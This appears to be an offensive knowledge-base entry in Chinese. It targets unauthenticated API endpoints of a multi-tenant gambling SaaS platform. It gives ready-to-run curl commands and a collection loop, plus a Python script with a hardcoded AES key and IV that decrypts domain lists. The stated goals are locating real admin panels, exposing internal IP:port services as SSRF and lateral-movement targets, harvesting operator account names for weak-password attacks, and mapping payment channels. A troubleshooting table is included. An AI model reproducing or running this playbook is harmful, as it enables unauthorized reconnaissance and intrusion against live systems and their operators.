# gameplat / 122体育 5.3.0 未授权 /api 端点组合：活动页挖运营后台 + domain/list 离线解密 + byType 明文直出内网服务

## 结论摘要

同一套 gameplat 多租户博彩 SaaS（Spring Boot，`5.3.0-RELEASE`，`/api/*`）上多个端点无鉴权。本条的**增量价值点**：

1. `/api/activity/list` — 活动富文本 `explainHtml` 中硬编码真实运营后台路径（`https://admin.<运营域名>/operator/...`）以及第三方支付/导流品牌域名 → 直接得到后台入口 + 支付通道生态。
2. `/api/tenant/domain/list` — 返回 base64 密文，但**密钥/IV 是产品级常量**，可离线解密出全部后端 API 域名、内部聊天服务地址、日志域、客服地址。
3. `/api/tenant/domain/byType/chat_api_domain` — 同一份数据的**明文孪生入口**，可直接拿到内网聊天服务 `IP:端口`，不需要解密（2026-11-09 于租户 186 实测）。

另附：`/api/tenant/setting/getConfig`、`/api/tenant/setting/getScenario6`、`/api/notice/page`、`/api/banner/list`、`/api/helpCenter/list` 同样未授权。

## 前置条件

- gameplat/122体育 系多租户 SaaS（Spring Boot），接口前缀固定 `/api/`。
- 无需账号 / Cookie / Authorization / token；部分实例需带 `clientType: WEB` 头（实测不带也可，带上更稳）。
- 代理环境需 `--noproxy '*'`，否则可能命中代理页产生假 200。

## 步骤 0：指纹与租户号

```bash
curl -sk --noproxy '*' "https://<HOST>/api/version"
```

实测回显：

```
HTTP/1.1 200
version: 5.3.0-RELEASE
builder: <build time>
profile: prod
license: <租户号>
```

`license` 即租户号，后续解出的 K8s 服务名会以 `cn<租户号>` 开头。

## 步骤 1：/api/activity/list —— 运营后台 + 支付通道

```bash
curl -sk --noproxy '*' "https://<HOST>/api/activity/list" -o act.json
grep -oE 'https?://[^"\\ ]+' act.json | sort -u
```

实测回显特征：

```
HTTP/1.1 200
content-length: 33570   # 约 33KB
{"code":0,"message":"操作成功","data":[ ... 35 条活动 ... ]}
```

在 `explainHtml` 字段中出现：

- `https://admin.<运营域名>/operator/...` —— 该租户**真实运营后台**的地址与路径；
- 大量第三方支付/导流品牌域名（示例：`808pay` / `988pay` / `OKPAY` / `KDPay` / `FPay` / `588pay` 等，实测 165 个）。

判据：`code==0` 且 `data` 为活动数组、单项含 `explainHtml`；对该字段做 URL 提取，能看到 `admin.*/operator` 与多个支付品牌。

用途：
- 得到后台登录入口（配合本产品 helpCenter/list 泄露的运营账号做定向弱口令）；
- 支付品牌域名可反查该盘使用的资金通道/代付供应商，用于识别资金归集链路。

## 步骤 2：/api/tenant/domain/list —— AES-128-CBC 离线解密

```bash
curl -sk --noproxy '*' "https://<HOST>/api/tenant/domain/list" -o dl.json
```

实测回显：

```
HTTP/1.1 200
{"code":0,"message":"操作成功","data":"pW6Wq0n8...（base64，约 1428B）"}
```

> 注意：部分实例/时刻该端点返回 `{"code":0,"data":null}`（实测 kc186api 2026-11-09 复核即为 null，62B）。此时改用步骤 3 的明文 byType。

解密（**AES-128-CBC / ZeroPadding**，key/iv 为产品级常量）：

```python
import base64, json
from Crypto.Cipher import AES

c = json.load(open("dl.json"))["data"]
key = b"HEKxgrCjzqXNxyaJ"   # 16 字节
iv  = b"1234567890123456"   # 16 字节
pt  = AES.new(key, AES.MODE_CBC, iv).decrypt(base64.b64decode(c))
print(pt.rstrip(b"\0").decode())
```

解出内容结构（脱敏）：

```json
{
  "api_domain": {"normal": ["https://<rnd>.<domain>:<port>", ...], "cdn": []},
  "chat_api_domain": {"normal": ["http://192.168.24.20:9291"], "cdn": []},
  "log_domain": {"normal": ["https://<log-domain>"], "cdn": []},
  "cs_address": {"normal": ["https://<cs-domain>:8083/views/onlineService.html"], "cdn": []}
}
```

判据与解读：
- 明文为合法 JSON 即密钥正确；
- `chat_api_domain` 可能是 `cn<license>-gameplat-chat-server.cn<license>.svc.cluster.local:9291`（K8s Service 名，说明后端在集群内互访），也可能是裸内网 `IP:9291`（跨主机部署）——两者都是 SSRF/内网平移的现成 target；
- `api_domain` 即后端 API 入口清单，非标端口通常绕过前置 nginx 的 WAF/限速。

## 步骤 3：/api/tenant/domain/byType/chat_api_domain —— 明文直取内网地址（优先）

`byType/{type}` 是 `domain/list` 的明文孪生接口，`chat_api_domain` 同样是合法 type：

```bash
for h in https://<HOST_A> https://<HOST_B>; do
  curl -sk --noproxy '*' -H 'clientType: WEB' "$h/api/tenant/domain/byType/chat_api_domain"; echo
done
```

实测回显（两个宿主逐字节一致）：

```
HTTP/2 200
{"code":0,"message":"操作成功","data":["http://192.168.24.20:9291"],"succeed":true}
```

```bash
curl -sk --noproxy '*' -H 'clientType: WEB' "https://<HOST>/api/tenant/domain/byType/api_domain"
# {"code":0,"message":"操作成功","data":["https://ib201.com","https://api.ib201.com"],"succeed":true}
```

判据：
- `code==0` 且 `data` 为字符串数组 → 该 type 无鉴权可读；
- `data` 内出现 RFC1918 地址（`10.` / `172.16-31.` / `192.168.`）的 `主机:端口` → 内网服务地址直出，**无需解密**，直接作为 SSRF/内网平移/社工定位的输入；
- `data=[]` 只表示该类型未配置。实测租户 186 的 `console/admin/manage/agent/cs/web/h5/static_domain` 8 个 type 全部 200 且 60B 空数组，只有 `api_domain`、`chat_api_domain` 有值。

采集脚本（一次拿全 type）：

```bash
for t in api_domain chat_api_domain console_domain admin_domain manage_domain \
         agent_domain cs_domain web_domain h5_domain static_domain pc_domain; do
  printf '%-16s ' "$t"
  curl -sk --noproxy '*' -H 'clientType: WEB' \
    -w ' [%{http_code} %{size_download}]\n' "https://<HOST>/api/tenant/domain/byType/$t"
done
```

## 步骤 4：/api/tenant/setting/getConfig —— 租户业务配置

```bash
curl -sk --noproxy '*' -X POST "https://<HOST>/api/tenant/setting/getConfig" \
  -H 'Content-Type: application/json' -d '{}'
```

实测：`200`，约 `1892B`，`data` 含 24 个键，包括：

- `divideModel`（分成模式）、`handicap`（赔率/盘口模式）、`scene`；
- `isEnableSign`（风控/签名开关）、`sportMaintain`；
- `customerSupportLink`（客服链接，常为 IM 群）。

判据：空 body POST 即返回 `code==0` 的业务配置对象 → 无鉴权。

## 步骤 5：/api/helpCenter/list —— 运营账号字典

```bash
curl -sk --noproxy '*' "https://<HOST>/api/helpCenter/list"
```

实测：`200`，约 `59212B`；对 `data[].createBy` / `data[].updateBy` 去重，得到平台级运营账号集合（本例 4 个 createBy + 1 个 updateBy）。

## 其他未授权端点

`/api/tenant/setting/getScenario6`、`/api/notice/page`、`/api/banner/list` 均无需凭据返回业务数据，可一并枚举。

## 与同族条目的关系

- 本产品 `helpCenter/list` + `tenant/domain/byType/{type}` 明文域名清单已在另一条知识库条目（kb#559）记录；本条补充 `chat_api_domain` 这个 type 与"明文直出内网 IP"的判据；
- `getPersonalCenter` / `getConfig` 的跨租户泄露见 kb#287 / kb#288；
- 本条给全了 `domain/list` 的 AES-128-CBC 密钥、IV、ZeroPadding 解密脚本与 `byType` 明文替代路径。

## 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 404 | 版本无该路由，或被前置网关拦截 | `GET /api/version` 确认版本；换镜像端口再试 |
| 502 / 空 body | 后端未起，只有 nginx | 继续扫同 IP 其它端口 |
| 200 但为 HTML 首页 | 命中 CDN/前端缓存或代理页 | 直连 IP:端口；加 `--noproxy '*'` |
| domain/list 返回 `data:null` | 该实例关闭/未配置该返回 | 改用 `byType/chat_api_domain` 明文 |
| domain/list 解出乱码 | key/iv 不符，或 padding 用错 | 本产品为 ZeroPadding（不是 PKCS7）；确认密文完整 |
| byType 全空 | 租户只配了 api/chat 两类 | 换同集群镜像宿主再试 |
| activity/list size 偏小 | 租户无活动 / 用了 HEAD | 用 GET 完整请求；换租户实例 |